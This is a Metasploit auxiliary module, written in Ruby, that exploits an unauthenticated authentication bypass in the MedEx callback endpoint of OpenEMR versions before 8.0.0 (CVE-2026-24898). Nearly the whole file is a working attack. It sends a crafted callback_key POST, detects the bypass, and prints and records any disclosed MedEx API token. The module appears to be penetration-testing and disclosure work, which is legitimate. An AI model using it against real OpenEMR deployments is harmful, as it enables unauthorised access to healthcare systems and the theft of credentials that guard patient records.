class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0 MedEx Callback Unauthenticated Auth Bypass / Token Disclosure',
        'Description' => %q{
          The MedEx callback endpoint (library/MedEx/MedEx.php) sets $ignoreAuth = true and,
          when the POST parameter callback_key is supplied, invokes MedEx->login() and echoes
          the response without any authentication. An unauthenticated attacker reaches the
          privileged MedEx login path; on a deployment with MedEx configured this discloses
          the practice's MedEx API token (JWT). This module confirms the unauthenticated auth
          bypass by verifying that callback_key flips the handler from the auth-blocked
          Not logged in path to the processed path.
        },
        'Author' => [
          'Rezwanul Haque',
          'AMENDER'
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-24898']
        ],
        'DisclosureDate' => 'Mar 15, 2026',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'Base path to OpenEMR', '/']),
        OptString.new('SITE', [true, 'OpenEMR site name', 'default']),
        OptString.new('CALLBACK_KEY', [true, 'Value for callback_key parameter', 'amender_probe'])
      ]
    )
  end

  def run
    endpoint = normalize_uri(target_uri.path, 'library', 'MedEx', 'MedEx.php')
    site = datastore['SITE']
    callback_key = datastore['CALLBACK_KEY']

    print_status("Target: #{rhost}:#{rport} (UNAUTHENTICATED - MedEx callback bypass)")

    print_status("Sending baseline request without callback_key...")
    baseline_res = send_request_cgi(
      'method' => 'GET',
      'uri' => endpoint,
      'vars_get' => {
        'site' => site
      }
    )

    if baseline_res.nil?
      print_error("Connection failed during baseline request")
      return
    end

    baseline_blocked = baseline_res.body.to_s.downcase.include?('not logged in')
    print_status("Baseline (no callback_key): HTTP #{baseline_res.code}, blocked=#{baseline_blocked ? 'yes' : 'no'}")

    print_status("Sending callback_key request to bypass authentication...")
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => endpoint,
      'vars_get' => {
        'site' => site
      },
      'vars_post' => {
        'callback_key' => callback_key
      }
    )

    if res.nil?
      print_error("Connection failed during exploit request")
      return
    end

    body = res.body.to_s
    body_lower = body.downcase

    print_status("callback_key request: HTTP #{res.code}, len=#{body.length}")

    if res.code == 200 && (body_lower.include?('"token"') || body_lower.include?('"token":') || (body_lower.include?('token') && body_lower.include?('jwt')))
      print_good("CONFIRMED: MedEx token DISCLOSED to an unauthenticated request!")
      print_good("[+] File content:")
      print_line(body[0, 500])

      report_note(
        host: rhost,
        port: rport,
        proto: 'tcp',
        type: 'openemr.medex.token',
        data: body
      )
      return
    end

    processed = (res.code == 200) && !body_lower.include?('not logged in')

    if processed && baseline_blocked
      print_good("CONFIRMED: unauthenticated auth bypass - callback_key reaches the privileged MedEx login path")
      print_status("(No JWT present: MedEx service not configured - token disclosure would occur on configured deployment)")
      print_good("[+] File content:")
      print_line(body[0, 200])

      report_note(
        host: rhost,
        port: rport,
        proto: 'tcp',
        type: 'openemr.medex.auth_bypass',
        data: 'Auth bypass confirmed - MedEx callback endpoint accessible without authentication'
      )
      return
    end

    print_error("[-] Not confirmed (endpoint did not exhibit the unauthenticated bypass)")
  end
end